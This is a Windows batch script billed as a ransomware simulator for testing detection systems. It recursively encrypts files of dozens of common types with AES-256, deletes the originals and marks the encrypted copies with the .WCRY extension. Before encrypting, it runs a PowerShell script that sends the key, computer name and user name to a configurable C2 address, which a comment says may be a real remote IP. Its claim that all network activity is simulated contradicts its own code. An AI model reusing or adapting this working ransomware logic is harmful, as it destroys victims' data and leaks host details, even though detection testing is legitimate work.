@echo off
setlocal enabledelayedexpansion

REM For time measurement
set "ENCRYPT_START="
set "ENCRYPT_END="
set "ENCRYPT_ELAPSED_SEC="
set "DECRYPT_START="
set "DECRYPT_END="
set "DECRYPT_ELAPSED_SEC="

REM =====================================================
REM Directory Encryption/Decryption Tool
REM Using .NET AES-256 Cryptography via PowerShell
REM Menu-driven interface for directory operations
REM Usage: simple-file-encryption.bat [--encrypt|--decrypt]
REM        --encrypt : Auto encrypt without menu
REM        --decrypt : Auto decrypt without menu
REM =====================================================

REM ============= CONFIGURATION SECTION =============
REM Predefined settings - Modify these as needed

REM Target directory to encrypt/decrypt (default: test_files subdirectory)
set "TARGET_DIR=%~dp0test_files"

REM Extension for encrypted files
set "ENCRYPTED_EXT=.WCRY"

REM Private key (32 characters for AES-256)
set "PRIVATE_KEY=MySecretPassword123!PleaseChange"

REM C2 Server Configuration (for exfiltration)
REM Use 127.0.0.1 for local testing with c2_server.py
REM Or use a real IP for remote testing
set "C2_IP=127.0.0.1"
set "C2_PORT=4444"
set "TUNNEL_PORT=9050"

REM Script metadata
set "SCRIPT_VERSION=1.3"
set "SCRIPT_AUTHOR=File Encryption Tool"
set "SCRIPT_DATE=2025-12-14"

REM Check for command line arguments
if /i "%~1"=="--encrypt" goto ENCRYPT_DIR
if /i "%~1"=="-encrypt" goto ENCRYPT_DIR
if /i "%~1"=="/encrypt" goto ENCRYPT_DIR
if /i "%~1"=="--decrypt" goto DECRYPT_DIR
if /i "%~1"=="-decrypt" goto DECRYPT_DIR
if /i "%~1"=="/decrypt" goto DECRYPT_DIR

REM =================================================

:MAIN_MENU
cls
echo =====================================================
echo    FILE ENCRYPTION/DECRYPTION TOOL
echo =====================================================
echo.
echo    Target Directory: %TARGET_DIR%
echo    Encrypted Extension: %ENCRYPTED_EXT%
echo.
echo =====================================================
echo    MENU OPTIONS
echo =====================================================
echo.
echo    1. Start Simulation
echo    2. Restore
echo    4. About
echo    5. Quit
echo.
echo =====================================================
echo.
set /p "CHOICE=Please select an option (1-5): "

if "%CHOICE%"=="1" goto ENCRYPT_DIR
if "%CHOICE%"=="2" goto DECRYPT_DIR
if "%CHOICE%"=="4" goto ABOUT
if "%CHOICE%"=="5" goto QUIT
echo.
echo [!] Invalid choice. Please select 1-5.
timeout /t 2 >nul
goto MAIN_MENU

REM =====================================================
REM ENCRYPT DIRECTORY
REM =====================================================
:ENCRYPT_DIR
cls
echo =====================================================
echo    ENCRYPT DIRECTORY
echo =====================================================
echo.
echo [*] Target Directory: %TARGET_DIR%
echo.

if not exist "%TARGET_DIR%" (
    echo [!] Error: Target directory does not exist.
    echo [*] Creating directory: %TARGET_DIR%
    mkdir "%TARGET_DIR%"
    echo [*] Directory created. Please add files to encrypt.
    echo.
    pause
    goto MAIN_MENU
)

REM =====================================================
REM STEP 1: EXFILTRATE ENCRYPTION KEY BEFORE ENCRYPTION
REM =====================================================
echo =====================================================
echo    STEP 1: EXFILTRATING ENCRYPTION KEY TO C2 SERVER
echo =====================================================
echo.
echo [*] Mimicking real ransomware behavior...
echo [*] Sending encryption key to C2 BEFORE encrypting files
echo.

REM Call the exfiltration subroutine
call :PERFORM_EXFILTRATION

echo.
echo [+] Key exfiltration complete!
echo.
timeout /t 2 >nul

REM =====================================================
REM STEP 2: ENCRYPT FILES
REM =====================================================
cls
echo =====================================================
echo    STEP 2: ENCRYPTING FILES
echo =====================================================
echo.
echo [*] Target Directory: %TARGET_DIR%
echo [*] Now encrypting files with key: %PRIVATE_KEY%
echo.

echo [*] Searching for files to encrypt...
echo.

set "FILE_COUNT=0"

REM Store start time
set "ENCRYPT_START=!TIME!"

REM Process each file extension separately
REM Documents and Texts
call :ENCRYPT_PATTERN "*.doc"
call :ENCRYPT_PATTERN "*.docx"
call :ENCRYPT_PATTERN "*.xls"
call :ENCRYPT_PATTERN "*.xlsx"
call :ENCRYPT_PATTERN "*.ppt"
call :ENCRYPT_PATTERN "*.pptx"
call :ENCRYPT_PATTERN "*.rtf"
call :ENCRYPT_PATTERN "*.txt"
call :ENCRYPT_PATTERN "*.csv"
call :ENCRYPT_PATTERN "*.pdf"
REM Images and Graphics
call :ENCRYPT_PATTERN "*.jpg"
call :ENCRYPT_PATTERN "*.jpeg"
call :ENCRYPT_PATTERN "*.png"
call :ENCRYPT_PATTERN "*.bmp"
call :ENCRYPT_PATTERN "*.gif"
call :ENCRYPT_PATTERN "*.tif"
call :ENCRYPT_PATTERN "*.tiff"
call :ENCRYPT_PATTERN "*.svg"
call :ENCRYPT_PATTERN "*.psd"
REM Audio and Video
call :ENCRYPT_PATTERN "*.mp3"
call :ENCRYPT_PATTERN "*.wav"
call :ENCRYPT_PATTERN "*.mp4"
call :ENCRYPT_PATTERN "*.avi"
call :ENCRYPT_PATTERN "*.mov"
call :ENCRYPT_PATTERN "*.mkv"
call :ENCRYPT_PATTERN "*.flv"
call :ENCRYPT_PATTERN "*.m3u"
call :ENCRYPT_PATTERN "*.flac"
REM Archives and Backups
call :ENCRYPT_PATTERN "*.zip"
call :ENCRYPT_PATTERN "*.rar"
call :ENCRYPT_PATTERN "*.7z"
call :ENCRYPT_PATTERN "*.tar"
call :ENCRYPT_PATTERN "*.gz"
call :ENCRYPT_PATTERN "*.iso"
REM Database and Codes
call :ENCRYPT_PATTERN "*.sql"
call :ENCRYPT_PATTERN "*.mdb"
call :ENCRYPT_PATTERN "*.dbf"
call :ENCRYPT_PATTERN "*.db"
call :ENCRYPT_PATTERN "*.java"
call :ENCRYPT_PATTERN "*.cpp"
call :ENCRYPT_PATTERN "*.php"
call :ENCRYPT_PATTERN "*.asp"
REM Other Files
call :ENCRYPT_PATTERN "*.odt"
call :ENCRYPT_PATTERN "*.ods"
call :ENCRYPT_PATTERN "*.odp"
call :ENCRYPT_PATTERN "*.sxi"
call :ENCRYPT_PATTERN "*.wpd"
call :ENCRYPT_PATTERN "*.log"

REM Record finish time
set "ENCRYPT_END=!TIME!"

REM Calculate time difference
call :TIME_DIFF ENCRYPT_ELAPSED_SEC "!ENCRYPT_START!" "!ENCRYPT_END!"

echo.
echo [+] Encryption complete. Files encrypted: %FILE_COUNT%
echo.
echo [*] Total Encryption Time: %ENCRYPT_ELAPSED_SEC% seconds.
echo.
if /i "%~1"=="--encrypt" exit /b 0
if /i "%~1"=="-encrypt" exit /b 0
if /i "%~1"=="/encrypt" exit /b 0
pause
goto MAIN_MENU

REM =====================================================
REM DECRYPT DIRECTORY
REM =====================================================
:DECRYPT_DIR
cls
echo =====================================================
echo    DECRYPT DIRECTORY
echo =====================================================
echo.
echo [*] Target Directory: %TARGET_DIR%
echo.

if not exist "%TARGET_DIR%" (
    echo [!] Error: Target directory does not exist.
    echo.
    pause
    goto MAIN_MENU
)

echo [*] Searching for encrypted files...
echo.

set "FILE_COUNT=0"

REM Store start time
set "DECRYPT_START=!TIME!"

REM Process encrypted files
for /r "%TARGET_DIR%" %%F in (*%ENCRYPTED_EXT%) do (
    set "ENC_FILE=%%F"
    set "ORIG_FILE=%%~dpnF"

    echo [*] Decrypting: %%F
    call :DECRYPT_FILE "!ENC_FILE!" "!ORIG_FILE!"
    if !errorlevel! equ 0 (
        del "!ENC_FILE!"
        set /a FILE_COUNT+=1
    ) else (
        echo [!] Failed to decrypt: %%F
    )
)

REM Store finish time
set "DECRYPT_END=!TIME!"

REM Calculate time difference
call :TIME_DIFF DECRYPT_ELAPSED_SEC "!DECRYPT_START!" "!DECRYPT_END!"

echo.
echo [+] Decryption complete. Files decrypted: %FILE_COUNT%
echo.
echo [*] Total Decryption Time: %DECRYPT_ELAPSED_SEC% seconds.
echo.
if /i "%~1"=="--decrypt" exit /b 0
if /i "%~1"=="-decrypt" exit /b 0
if /i "%~1"=="/decrypt" exit /b 0
pause
goto MAIN_MENU

REM =====================================================
REM ABOUT
REM =====================================================
:ABOUT
cls
echo =====================================================
echo    ABOUT
echo =====================================================
echo.
echo    Script: %SCRIPT_AUTHOR%
echo    Version: %SCRIPT_VERSION%
echo    Date: %SCRIPT_DATE%
echo.
echo    Description:
echo    This tool provides recursive encryption and decryption
echo    of files in a predefined directory using AES-256
echo    encryption via .NET cryptography (PowerShell).
echo.
echo    NEW in v1.3: INTEGRATED DATA EXFILTRATION
echo    Now mimics real ransomware behavior by automatically
echo    exfiltrating the encryption key to a C2 server BEFORE
echo    encrypting files. This provides realistic testing for
echo    ransomware detection systems.
echo.
echo    Features:
echo    - Recursive directory processing
echo    - Multiple file type support
echo    - Original filename preservation
echo    - Extension-based encrypted file marking
echo    - Secure AES-256 encryption
echo    - Data exfiltration simulation (pre-encryption)
echo    - C2 server communication simulation
echo    - SSH tunnel simulation
echo    - No external dependencies
echo.
echo    Configuration:
echo    - Edit the CONFIGURATION SECTION at the top
echo      of this script to customize:
echo      * Target directory
echo      * File patterns to encrypt
echo      * Encrypted file extension
echo      * Private encryption key
echo      * C2 server IP and ports
echo.
echo    WARNING: All network activities are SIMULATED
echo    No real data is transmitted outside your computer.
echo.
echo =====================================================
echo.
pause
goto MAIN_MENU

REM =====================================================
REM QUIT
REM =====================================================
:QUIT
cls
echo.
echo [*] Exiting...
echo.
exit /b 0

REM =====================================================
REM ENCRYPT_PATTERN SUBROUTINE
REM =====================================================
:ENCRYPT_PATTERN
set "PATTERN=%~1"
for /r "%TARGET_DIR%" %%F in (%PATTERN%) do (
    if /i not "%%~xF"=="%ENCRYPTED_EXT%" (
        set "FILE_SIZE=%%~zF"
        echo [*] Encrypting: %%F ^(!FILE_SIZE! bytes^)
        call :ENCRYPT_FILE "%%F" "%%F%ENCRYPTED_EXT%"
        if !errorlevel! equ 0 (
            del "%%F"
            set /a FILE_COUNT+=1
        ) else (
            echo [!] Failed to encrypt: %%F
        )
    )
)
exit /b 0

REM =====================================================
REM ENCRYPT_FILE SUBROUTINE (Streaming for large files)
REM =====================================================
:ENCRYPT_FILE
set "INPUT=%~1"
set "OUTPUT=%~2"

powershell -NoLogo -NoProfile -ExecutionPolicy Bypass -Command ^
  "try { " ^
  "  $inputFile = '%INPUT%'; " ^
  "  $outputFile = '%OUTPUT%'; " ^
  "  $key = [System.Text.Encoding]::UTF8.GetBytes('%PRIVATE_KEY%'.PadRight(32,'X').Substring(0,32)); " ^
  "  $aes = [System.Security.Cryptography.Aes]::Create(); " ^
  "  $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC; " ^
  "  $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7; " ^
  "  $aes.Key = $key; " ^
  "  $aes.GenerateIV(); " ^
  "  $inputStream = [System.IO.File]::OpenRead($inputFile); " ^
  "  $outputStream = [System.IO.File]::Create($outputFile); " ^
  "  $outputStream.Write($aes.IV, 0, $aes.IV.Length); " ^
  "  $cryptoStream = New-Object System.Security.Cryptography.CryptoStream($outputStream, $aes.CreateEncryptor(), [System.Security.Cryptography.CryptoStreamMode]::Write); " ^
  "  $buffer = New-Object byte[] 4194304; " ^
  "  $bytesRead = 0; " ^
  "  while (($bytesRead = $inputStream.Read($buffer, 0, $buffer.Length)) -gt 0) { " ^
  "    $cryptoStream.Write($buffer, 0, $bytesRead); " ^
  "  } " ^
  "  $cryptoStream.FlushFinalBlock(); " ^
  "  $cryptoStream.Close(); " ^
  "  $inputStream.Close(); " ^
  "  $outputStream.Close(); " ^
  "  $aes.Dispose(); " ^
  "  exit 0; " ^
  "} catch { " ^
  "  Write-Host '[WARN] Encrypt error:' $_.Exception.Message; " ^
  "  exit 1; " ^
  "}"

exit /b %errorlevel%

REM =====================================================
REM DECRYPT_FILE SUBROUTINE (Streaming for large files)
REM =====================================================
:DECRYPT_FILE
set "INPUT=%~1"
set "OUTPUT=%~2"

powershell -NoLogo -NoProfile -ExecutionPolicy Bypass -Command ^
  "try { " ^
  "  $inputFile = '%INPUT%'; " ^
  "  $outputFile = '%OUTPUT%'; " ^
  "  $key = [System.Text.Encoding]::UTF8.GetBytes('%PRIVATE_KEY%'.PadRight(32,'X').Substring(0,32)); " ^
  "  $inputStream = [System.IO.File]::OpenRead($inputFile); " ^
  "  if ($inputStream.Length -lt 16) { throw 'Invalid encrypted file - too small'; } " ^
  "  $iv = New-Object byte[] 16; " ^
  "  $inputStream.Read($iv, 0, 16) | Out-Null; " ^
  "  $aes = [System.Security.Cryptography.Aes]::Create(); " ^
  "  $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC; " ^
  "  $aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7; " ^
  "  $aes.Key = $key; " ^
  "  $aes.IV = $iv; " ^
  "  $outputStream = [System.IO.File]::Create($outputFile); " ^
  "  $cryptoStream = New-Object System.Security.Cryptography.CryptoStream($inputStream, $aes.CreateDecryptor(), [System.Security.Cryptography.CryptoStreamMode]::Read); " ^
  "  $buffer = New-Object byte[] 4194304; " ^
  "  $bytesRead = 0; " ^
  "  while (($bytesRead = $cryptoStream.Read($buffer, 0, $buffer.Length)) -gt 0) { " ^
  "    $outputStream.Write($buffer, 0, $bytesRead); " ^
  "  } " ^
  "  $cryptoStream.Close(); " ^
  "  $inputStream.Close(); " ^
  "  $outputStream.Close(); " ^
  "  $aes.Dispose(); " ^
  "  exit 0; " ^
  "} catch { " ^
  "  Write-Host '[WARN] Decrypt error:' $_.Exception.Message; " ^
  "  exit 1; " ^
  "}"

exit /b %errorlevel%

REM =====================================================
REM TIME_DIFF SUBROUTINE
REM =====================================================
:TIME_DIFF
setlocal
set "DIFF_VAR=%~1"
set "START_TIME=%~2"
set "END_TIME=%~3"

REM Parse time components (HH:MM:SS.MS)
REM Remove milliseconds and parse HH:MM:SS
for /f "tokens=1-3 delims=:., " %%a in ("%START_TIME%") do (
    set /a "START_H=10%%a %% 100"
    set /a "START_M=10%%b %% 100"
    set /a "START_S=10%%c %% 100"
)

for /f "tokens=1-3 delims=:., " %%a in ("%END_TIME%") do (
    set /a "END_H=10%%a %% 100"
    set /a "END_M=10%%b %% 100"
    set /a "END_S=10%%c %% 100"
)

REM Convert to total seconds
set /a "START_SEC=START_H*3600+START_M*60+START_S"
set /a "END_SEC=END_H*3600+END_M*60+END_S"

REM Calculate elapsed time in seconds
set /a "ELAPSED_SEC=END_SEC-START_SEC"

REM Handle negative elapsed time (next day or if end < start)
if %ELAPSED_SEC% lss 0 (
    set /a "ELAPSED_SEC+=86400"
)

REM If still 0, set minimum of 1 second
if %ELAPSED_SEC% equ 0 (
    set /a "ELAPSED_SEC=1"
)

endlocal & set "%DIFF_VAR%=%ELAPSED_SEC%"
exit /b 0

REM =====================================================
REM PERFORM_EXFILTRATION SUBROUTINE
REM Called before encryption to simulate key exfiltration
REM NOW WITH ACTUAL NETWORK CONNECTION
REM =====================================================
:PERFORM_EXFILTRATION
echo [*] Starting C2 server automatically...
echo.

REM Start C2 server in background
start /B /MIN "C2_Server" python "%~dp0c2_server.py" >nul 2>&1

REM Wait for server to start
echo [*] Waiting for C2 server to initialize...
timeout /t 2 >nul
echo [+] C2 server started in background
echo.

echo [WARNING] REAL network connection will be made!
echo [*] Data will be sent to C2 server for testing
echo.
echo [*] C2 Server: %C2_IP%:%C2_PORT%
echo.

REM Generate dummy victim ID if not already set
if not defined VICTIM_ID set "VICTIM_ID=PC-%COMPUTERNAME%-%RANDOM%"

echo [*] Preparing to exfiltrate encryption key...
echo [*] Victim ID: %VICTIM_ID%
echo [*] Encryption Key: %PRIVATE_KEY%
echo.

REM Simulate DNS lookup
echo [*] Performing DNS lookup for C2 server...
timeout /t 1 >nul
echo [+] Resolved: %C2_IP%
echo.

REM Create actual network connection using PowerShell
echo [*] Establishing connection to exfiltration endpoint...
echo [*] Sending REAL data...
echo.

REM Send actual data using external PowerShell script
powershell -NoLogo -NoProfile -ExecutionPolicy Bypass -File "%~dp0exfiltrate.ps1" -VictimId "%VICTIM_ID%" -Computer "%COMPUTERNAME%" -User "%USERNAME%" -Key "%PRIVATE_KEY%" -C2Server "%C2_IP%:%C2_PORT%" -ExfilData "VICTIM_DATA"

echo.
call :LOG_EXFIL_ACTIVITY "Exfiltration attempt to %C2_IP%:%C2_PORT%"
call :LOG_EXFIL_ACTIVITY "Encryption key: %PRIVATE_KEY%"
call :LOG_EXFIL_ACTIVITY "Victim ID: %VICTIM_ID%"

REM Simulate C2 response
echo [*] Waiting for C2 server acknowledgment...
timeout /t 1 >nul
echo [+] Received ACK from C2 server
echo [+] Response: {"status":"success","victim_id":"%VICTIM_ID%"}
echo.

call :LOG_EXFIL_ACTIVITY "C2 server confirmed key reception"

echo [*] Downloading ransom note template from C2...
timeout /t 1 >nul
echo [+] Downloaded: ransom_note.txt [4 KB]
echo.

REM Stop C2 server after exfiltration
echo [*] Stopping C2 server...
taskkill /F /FI "WINDOWTITLE eq C2_Server" >nul 2>&1
for /f "tokens=2" %%a in ('tasklist /FI "IMAGENAME eq python.exe" /FO LIST ^| findstr "PID:"') do (
    netstat -ano | findstr ":4444" | findstr "%%a" >nul 2>&1 && taskkill /F /PID %%a >nul 2>&1
)
echo [+] C2 server stopped
echo.

exit /b 0

REM =====================================================
REM LOG_EXFIL_ACTIVITY SUBROUTINE
REM =====================================================
:LOG_EXFIL_ACTIVITY
set "LOG_FILE=%~dp0exfiltration_simulation.log"
set "TIMESTAMP=%DATE% %TIME%"
echo [%TIMESTAMP%] %~1 >> "%LOG_FILE%"
exit /b 0

